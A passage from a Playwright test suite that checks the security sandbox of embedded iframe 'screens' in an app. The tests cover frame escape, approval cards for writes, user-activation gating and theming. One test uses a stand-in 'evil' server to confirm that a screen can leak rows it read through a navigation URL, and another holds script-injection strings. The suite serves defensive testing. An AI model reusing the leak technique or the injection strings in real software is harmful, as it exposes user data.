  await open(page, "dark", 1100, [["early", EARLY]], async () => {
    esc = await serveEvil(page, "early", 20_000);
  });
  await ready(page);
  await expect.poll(() => esc.served.length, { timeout: 20_000 }).toBe(1);
  const served = Date.now();
  const reads = () => page.evaluate(() => (window as unknown as { __reads: number }).__reads);
  const readsBefore = await reads();
  const dead = page.locator("#c-early [data-screen-state=failed]");
  await expect(dead).toHaveAttribute("data-screen-code", "frame_left", { timeout: 12_000 });
  const gone = Date.now() - served;
  await expect(page.locator("#c-early iframe")).toHaveCount(0);
  // The frame mounted before it moved, so it went within 10 s of the move.
  expect(gone).toBeLessThan(10_000 + 1_500);
  expect(await reads()).toBe(readsBefore);
  // A normal screen that beats lives past the limit: the fixture still draws.
  await expect((await frameOf(page, "c-fixture")).locator("[data-studio-stat]")).toBeVisible();
  await expect(page.locator("#c-fixture [data-screen-state=failed]")).toHaveCount(0);
  test.info().annotations.push({ type: "beat", description: `the frame went ${gone} ms after the move` });
});

test("P1-1 accepted limit: a screen can put rows it read in the URL of a navigation, and nothing else changes", async ({ page }) => {
  await open(page, "dark", 1100, [["leave", LEAVE]]);
  await ready(page);
  const frame = await frameOf(page, "c-leave");
  await expect(frame.locator("[data-leave]")).toBeVisible({ timeout: 20_000 });
  const esc = await serveEvil(page, "leave");
  const reads = () => page.evaluate(() => (window as unknown as { __reads: number }).__reads);
  const nav = () => page.evaluate(() => (window as unknown as { __nav: string[] }).__nav);
  const readsBefore = await reads();
  const navBefore = await nav();

  await frame.locator("[data-go=data]").click();
  await expect(page.locator("#c-leave [data-screen-state=failed]")).toHaveAttribute("data-screen-code", "frame_left", { timeout: 10_000 });
  // The limit, recorded in L1.md: the sandbox lets a frame with allow-scripts move
  // itself, so the rows that the screen read leave in the URL. The control is the
  // approval of the version (rule 15), not the frame.
  expect(esc.served).toHaveLength(1);
  expect(decodeURIComponent(new URL(esc.served[0]).searchParams.get("d") ?? "")).toMatch(/^\[\{"/);
  await page.waitForTimeout(2200);
  // The screen's own read is the only read. The page did not move, and no other cell changed.
  expect(await reads()).toBe(readsBefore + 1);
  expect(await nav()).toEqual(navBefore);
  expect(page.url()).toBe(`${ORIGIN}/`);
  await expect(page.locator("#c-leave iframe")).toHaveCount(0);
  await expect(page.locator("#c-app [data-studio-stat]")).toBeVisible();
  await expect((await frameOf(page, "c-hostile")).locator("[data-studio-stat]")).toBeVisible();
});

test("6, L1b D7: the screen SDK has the door only, no nav, and refusals carry a code", async ({ page }) => {
  await open(page);
  const { fixture } = await ready(page);
  const shape = await fixture.evaluate(async () => {
    const cc = (window as unknown as { cc: Record<string, Record<string, (...a: unknown[]) => Promise<unknown>>> }).cc;
    let refusal: { code?: string; message?: string } = {};
    try {
      await cc.door.read({ action: "object:visit.list", args: { q: "x".repeat(1_100_000) } });
    } catch (e) {
      refusal = { code: (e as { code?: string }).code, message: (e as Error).message };
    }
    return { keys: Object.keys(cc).sort(), refusal };
  });
  expect(shape.keys).toEqual(["door"]);
  expect(shape.refusal.code).toBe("limit_exceeded");
  expect(shape.refusal.message).toMatch(/went past a limit/);
});

test("7, 8: a link never moves the frame, an in-app href routes the parent, and <!--<script> leaves the bridge alive", async ({ page }) => {
  await open(page);
  const { hostile } = await ready(page);
  // S1: the bridge and the SDK of the hostile frame are alive, and the member text is intact.
  const alive = await hostile.evaluate(() => ({
    action: typeof (window as unknown as { ccAction?: unknown }).ccAction,
    icon: typeof (window as unknown as { ccIcon?: unknown }).ccIcon,
    door: typeof (window as unknown as { cc?: { door?: { read?: unknown } } }).cc?.door?.read,
    texts: document.querySelector("[data-hostile]")?.getAttribute("data-texts"),
  }));
  expect(alive).toEqual({ action: "function", icon: "function", door: "function", texts: "<!--<script>|</script><!--<script>|/<!--<script>/u" });

  const nav = () => page.evaluate(() => (window as unknown as { __nav: string[] }).__nav);
  await hostile.locator("[data-link=in]").click();
  await hostile.locator("[data-link=out]").click();
  await hostile.getByRole("link", { name: "Projects" }).click();
  await page.waitForTimeout(300);
  expect(await nav()).toEqual(["/crm?tab=deals", "/projects"]);
  expect(await hostile.evaluate(() => location.href)).toBe("about:srcdoc");
  await expect(hostile.locator("[data-hostile]")).toBeVisible();
});

/** The paint of the Stat in a frame, beside the `--cc-*` values it must follow. */
async function paint(frame: Frame) {
  return frame.evaluate(() => {
    const probe = document.createElement("div");
    probe.style.backgroundColor = "var(--cc-card)";
    probe.style.color = "var(--cc-primary)";
    document.body.appendChild(probe);
    const p = getComputedStyle(probe);
    const cc = { card: p.backgroundColor, primary: p.color };
    probe.remove();
    const stat = document.querySelector("[data-studio-stat]") as HTMLElement;
    const spark = stat.querySelector("polyline")?.closest("svg");
    return { statBg: getComputedStyle(stat).backgroundColor, spark: spark ? getComputedStyle(spark).color : null, cc };
  });
}

test("9: the Stat follows --cc-* in light mode, at compact density and under a changed accent", async ({ page }) => {
  await open(page, "light");
  const { fixture } = await ready(page);
  const light = await paint(fixture);
  expect(light.statBg).toBe(light.cc.card);
  expect(light.spark).toBe(light.cc.primary);
  await page.locator("#c-fixture iframe").evaluate((el) => {
    (el as HTMLIFrameElement).contentWindow?.postMessage({ __cc: true, kind: "theme", mode: "light", vars: { "--cc-primary": "rgb(120, 60, 200)" } }, "*");
  });
  await expect.poll(async () => (await paint(fixture)).spark).toBe("rgb(120, 60, 200)");
  await fixture.evaluate(() => document.documentElement.style.setProperty("--ui-scale", "0.875"));
  const compact = await paint(fixture);
  expect(compact.statBg).toBe(compact.cc.card);
});

// STU-L1c done-when 8. Mutation: let `CodeScreenCell`'s handler spend at once (no card) -> the
// row count is 1 before the click, and the case fails. Mutation: draw the card in the frame -> the
// card is not in the parent, and the case fails.
test("L1c 8: a screen that calls cc.door.run at load draws a card in the cell, and no row changes before Approve", async ({ page }) => {
  const decided: string[] = [];
  const reads: string[] = [];
  const seen = await open(page, "dark", 1100, [["asker", ASKER]], async () => {
    await page.route(`${ORIGIN}/api/agent-access/requests/**`, async (route) => {
      const u = new URL(route.request().url());
      if (u.pathname.endsWith("/decision")) {
        const body = route.request().postDataJSON() as { decision: string };
        decided.push(body.decision);
        return route.fulfill({ status: 200, contentType: "application/json",
          body: JSON.stringify({ state: body.decision === "approve" ? "approved" : "declined" }) });
      }
      reads.push(u.pathname);
      return route.fulfill({ status: 200, contentType: "application/json", body: JSON.stringify(ASK_REQUEST) });
    });
  });
  const cell = page.locator("#c-asker");
  const card = cell.locator(`[data-app-request-card="${ASK_RID}"]`);
  // A slow box compiles the screen late, so wait for its frame first.
  await expect(cell.locator("iframe")).toHaveCount(1, { timeout: 60_000 });
  const frame = await frameOf(page, "c-asker");
  await expect(frame.locator("[data-asker]")).toBeVisible({ timeout: 60_000 });
  await expect(card).toBeVisible({ timeout: 30_000 });
  // The card draws in the parent, under the frame, and the frame holds none.
  expect(await frame.locator("[data-app-request-card]").count()).toBe(0);
  await expect(frame.locator("[data-asker]")).toHaveAttribute("data-asker", "waiting");
  const before = await page.evaluate(() => {
    const w = window as unknown as { __rows: number; __asks: unknown[]; __spends: unknown[] };
    return { rows: w.__rows, asks: w.__asks, spends: w.__spends };
  });
  expect(before).toEqual({ rows: 0, asks: [["object:visit.create", { data: { site: "At load" } }]], spends: [] });
  expect(decided).toEqual([]);
  expect(reads).toEqual([`/api/agent-access/requests/${ASK_RID}`]);
  // STU-L1d done-when 5: the card of a screen uses the app's words, the Studio app icon and the app mark.
  await expect(card).toContainText("This app asks to change Visits.");
  await expect(card).toContainText("Text from the app. Check it.");
  await expect(card).not.toContainText("Text from the agent");
  await expect(card.locator("svg.lucide-hammer")).toHaveCount(1);
  await expect(card.locator("svg.lucide-bot")).toHaveCount(0);
  if (SHOTS) await cell.screenshot({ path: path.join(SHOTS, "l1c-card-dark.png") });
  // A new card ignores a click for ARM_MS (400 ms), so the member sees it first.
  await page.waitForTimeout(500);
  await cell.locator("[data-app-request-approve]").click();
  await expect(frame.locator("[data-asker]")).toHaveAttribute("data-asker", /^saved /, { timeout: 10_000 });
  await expect(card).toHaveCount(0);
  const after = await page.evaluate(() => {
    const w = window as unknown as { __rows: number; __spends: unknown[] };
    return { rows: w.__rows, spends: w.__spends };
  });
  expect(after).toEqual({ rows: 1, spends: [["object:visit.create", ASK_RID]] });
  expect(decided).toEqual(["approve"]);
  // The frame asked the network for nothing.
  expect(seen.filter((r) => r.fromFrame)).toEqual([]);
});

// ── STU-L1e (task 6191, owner answer 106acb63): a real click on Save stores at once ─────────────────
//
// A Playwright click is a real input of the browser, so it gives the page a user activation. Screen code
// cannot make one: `el.click()` gives none. Mutations, each turns a named case red:
//   - CustomScreen passes no `clickWrites` -> "L1e 7" draws a card.
//   - the dispatcher reads `hasActivation` in place of `parentActivation` -> no change in Chromium, so the unit
//     case "fails closed" in ccBridge.test.ts holds that rule.
//   - the gate passes two writes for one activation -> "L1e 5" stores two rows.
//   - the gate passes with no activation -> "L1e 4" stores at load.

/** The request routes of the card, as in "L1c 8". */
async function stubRequests(page: Page): Promise<void> {
  await page.route(`${ORIGIN}/api/agent-access/requests/**`, async (route) => {
    const u = new URL(route.request().url());
    if (u.pathname.endsWith("/decision")) {
      const body = route.request().postDataJSON() as { decision: string };
      return route.fulfill({ status: 200, contentType: "application/json",
        body: JSON.stringify({ state: body.decision === "approve" ? "approved" : "declined" }) });
    }
    return route.fulfill({ status: 200, contentType: "application/json", body: JSON.stringify(ASK_REQUEST) });
  });
}

async function writes(page: Page): Promise<{ rows: number; runs: unknown[]; asks: unknown[] }> {
  return page.evaluate(() => {
    const w = window as unknown as { __rows: number; __runs: unknown[]; __asks: unknown[] };
    return { rows: w.__rows, runs: w.__runs, asks: w.__asks };
  });
}

const UUID = /^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/;

/** `CLICK_SPAN_MS` of `ccBridge.ts`, read from the source, so the spec needs no alias of the app. */
const SPAN = Number(/export const CLICK_SPAN_MS = ([\d_]+);/
  .exec(fs.readFileSync(path.join(ROOT, "src/app/build/apps/lib/ccBridge.ts"), "utf8"))?.[1].replace(/_/g, ""));

/**
 * Wait until the page has no live activation, and the span since the mount of the frame is over. The test calls
 * nothing on the page meanwhile. A \`page.evaluate\` of Playwright is a user gesture, and the steps of a load can
 * give the page an activation too. The gate stamps the activation that is live at the mount (L1e D3), as for a
 * member who came to the page with a click.
 */
async function quiet(page: Page): Promise<void> {
  expect(SPAN).toBeGreaterThan(0);
  await page.waitForTimeout(SPAN + 1_000);
}

test("L1e 7: a real click on Save stores at once, with one key, and no card draws", async ({ page }) => {
  const seen = await open(page, "dark", 1100, [["clicker", CLICKER]], () => stubRequests(page), false, true);
  const cell = page.locator("#c-clicker");
  await expect(cell.locator("iframe")).toHaveCount(1, { timeout: 60_000 });
  const frame = await frameOf(page, "c-clicker");
  await expect(frame.locator("[data-clicker]")).toHaveAttribute("data-clicker", "idle", { timeout: 60_000 });
  await quiet(page);
  await frame.locator("[data-save]").click();
  await expect(frame.locator("[data-clicker]")).toHaveAttribute("data-clicker", "saved", { timeout: 10_000 });
  const got = await writes(page);
  expect(got.rows).toBe(1);
  expect(got.asks).toEqual([]);
  expect(got.runs).toHaveLength(1);
  const [action, args, opts] = got.runs[0] as [string, unknown, { click?: string }];
  expect([action, args]).toEqual(["object:visit.create", { data: { site: "By a click" } }]);
  expect(opts.click).toMatch(UUID);
  await expect(page.locator("[data-screen-ask]")).toHaveCount(0);
  expect(seen.filter((r) => r.fromFrame)).toEqual([]);
});

test("L1e 5: one click gives one write, so the second write of the click draws the card", async ({ page }) => {
  await open(page, "dark", 1100, [["clicker", CLICKER]], () => stubRequests(page), false, true);
  const cell = page.locator("#c-clicker");
  await expect(cell.locator("iframe")).toHaveCount(1, { timeout: 60_000 });
  const frame = await frameOf(page, "c-clicker");
  await expect(frame.locator("[data-clicker]")).toHaveAttribute("data-clicker", "idle", { timeout: 60_000 });
  await quiet(page);
  await frame.locator("[data-twice]").click();
  await expect(cell.locator(`[data-app-request-card="${ASK_RID}"]`)).toBeVisible({ timeout: 30_000 });
  const got = await writes(page);
  expect(got.rows).toBe(1);
  expect(got.runs.map((r) => (r as [string, { data: { site: string } }])[1].data.site)).toEqual(["First"]);
  expect(got.asks).toEqual([["object:visit.create", { data: { site: "Second" } }]]);
});

test("L1e 4: screen code that clicks Save itself draws the card, and nothing stores", async ({ page }) => {
  await open(page, "dark", 1100, [["clicker-auto", AUTO_CLICKER]], () => stubRequests(page), false, true);
  const cell = page.locator("#c-clicker-auto");
  await expect(cell.locator("iframe")).toHaveCount(1, { timeout: 60_000 });
  await expect(cell.locator(`[data-app-request-card="${ASK_RID}"]`)).toBeVisible({ timeout: 60_000 });
  const got = await writes(page);
  expect(got.runs).toEqual([]);
  expect(got.rows).toBe(0);
  expect(got.asks).toEqual([["object:visit.create", { data: { site: "By a click" } }]]);
});

test("L1e 1: with the fact off, a real click on Save draws the card of L1c", async ({ page }) => {
  await open(page, "dark", 1100, [["clicker", CLICKER]], () => stubRequests(page));
  const cell = page.locator("#c-clicker");
  await expect(cell.locator("iframe")).toHaveCount(1, { timeout: 60_000 });
  const frame = await frameOf(page, "c-clicker");
  await expect(frame.locator("[data-clicker]")).toHaveAttribute("data-clicker", "idle", { timeout: 60_000 });
  await quiet(page);
  await frame.locator("[data-save]").click();
  await expect(cell.locator(`[data-app-request-card="${ASK_RID}"]`)).toBeVisible({ timeout: 30_000 });
  const got = await writes(page);
  expect(got.runs).toEqual([]);
  expect(got.rows).toBe(0);
});

test("L1e D3: Chromium ends the activation of a click before CLICK_SPAN_MS", async ({ page }) => {
  await open(page, "dark", 1100, [["clicker", CLICKER]], () => stubRequests(page), false, true);
  const frame = await frameOf(page, "c-clicker");
  await expect(frame.locator("[data-clicker]")).toHaveAttribute("data-clicker", "idle", { timeout: 60_000 });
  await quiet(page);
  // A click in the frame gives the parent its activation too. The harness logs each change, with no gesture.
  await frame.locator("p[data-clicker]").click();
  await page.waitForTimeout(SPAN + 1_000);
  // The harness logs a change at its next tick, so the gesture of this evaluate is not in the log it gives.
  const log = await page.evaluate(() => (window as unknown as { __act: [number, boolean][] }).__act.slice());
  // The last change: the click turned the activation on, then the browser turned it off.
  const off = log.at(-1);
  const on = log.at(-2);
  expect([on?.[1], off?.[1]], JSON.stringify(log)).toEqual([true, false]);
  const lived = (off?.[0] ?? 0) - (on?.[0] ?? 0);
  expect(lived).toBeGreaterThan(1_000);
  expect(lived).toBeLessThan(SPAN);
  console.log(`L1e D3: the activation of a click lived ${lived} ms in this Chromium. CLICK_SPAN_MS is ${SPAN}.`);
});

test("captures for the visual review", async ({ page }) => {
  test.skip(!SHOTS, "set CUSTOM_SCREEN_SHOTS to write the captures");
  const dir = SHOTS as string;
  fs.mkdirSync(dir, { recursive: true });
  const shot = async (name: string) => {
    await page.waitForTimeout(400);
    await page.screenshot({ path: path.join(dir, `${name}.png`), fullPage: true });
  };
  await open(page, "dark");
  await ready(page);
  await shot("dark-1100");
  await page.unrouteAll({ behavior: "ignoreErrors" });
  page.removeAllListeners("request");
  await open(page, "light");
  let { fixture } = await ready(page);
  await shot("light-1100");
  for (const cell of ["c-fixture", "c-again", "c-hostile"]) {
    const f = await frameOf(page, cell);
    await f.evaluate(() => document.documentElement.style.setProperty("--ui-scale", "0.875"));
  }
  await page.evaluate(() => document.documentElement.style.setProperty("--ui-scale", "0.875"));
  await shot("light-compact-1100");
  await page.locator("iframe").evaluateAll((els) => els.forEach((el) =>
    (el as HTMLIFrameElement).contentWindow?.postMessage({ __cc: true, kind: "theme", mode: "light", vars: { "--cc-primary": "hsl(268 70% 50%)", "--cc-accent": "hsl(268 70% 50%)" } }, "*")));
  await shot("light-accent-1100");
  await page.unrouteAll({ behavior: "ignoreErrors" });
  page.removeAllListeners("request");
  await open(page, "dark", 390);
  ({ fixture } = await ready(page));
  await shot("dark-390");
  await fixture.getByRole("tab", { name: "Quotes" }).click();
  await shot("dark-390-quotes");
});

// STU-L1d done-when 6: the owner preview. Set `CUSTOM_SCREEN_SHOTS=<dir>` to write the captures of the failed
// cell (frame_left, code_paused, compile_failed, as a member and as the author) and of the card of a
// screen, in light mode, at compact density, under a changed accent and at 390 px.
test("L1d captures: the failed cell of each state and the card of a screen", async ({ page }) => {
  const dir = SHOTS;
  test.skip(!dir, "set CUSTOM_SCREEN_SHOTS to write the captures");
  fs.mkdirSync(dir as string, { recursive: true });
  const ids = ["frame_left", "code_paused", "compile_failed"].flatMap((c) => [`f-${c}-member`, `f-${c}-author`]).concat("f-card");
  const style = async (compact: boolean, accent: boolean) => {
    await page.evaluate(([c, a]) => {
      const root = document.documentElement.style;
      if (c) root.setProperty("--ui-scale", "0.875");
      if (a) for (const k of ["--primary", "--cc-primary", "--ring", "--cc-ring"]) root.setProperty(k, "hsl(268 70% 50%)");
    }, [compact, accent] as const);
    await page.waitForTimeout(300);
  };
  for (const [name, width, compact, accent] of [
    ["light-1100", 1100, false, false],
    ["light-compact-1100", 1100, true, false],
    ["light-compact-accent-1100", 1100, true, true],
    ["light-compact-accent-390", 390, true, true],
  ] as const) {
    await page.unrouteAll({ behavior: "ignoreErrors" });
    page.removeAllListeners("request");
    await open(page, "light", width, [], undefined, true);
    for (const id of ids) await expect(page.locator(`#${id}`)).toBeVisible({ timeout: 20_000 });
    await style(compact, accent);
    await page.screenshot({ path: path.join(dir as string, `l1d-${name}.png`), fullPage: true });
    if (width === 390) {
      for (const id of ids) await page.locator(`#${id}`).screenshot({ path: path.join(dir as string, `l1d-390-${id}.png`) });
    }
  }
  // The words that the owner reads in the captures.
  await expect(page.locator("#f-frame_left-member")).toContainText("The page stopped this screen, because it tried to leave its frame.");
  await expect(page.locator("#f-code_paused-member")).toContainText("Ask an admin to turn them on again.");
  await expect(page.locator("#f-compile_failed-author")).toContainText('may not import "date-fns"');
  await expect(page.locator("#f-compile_failed-member")).not.toContainText("date-fns");
  await expect(page.locator("#f-card")).toContainText("This app asks to change Visits.");
});
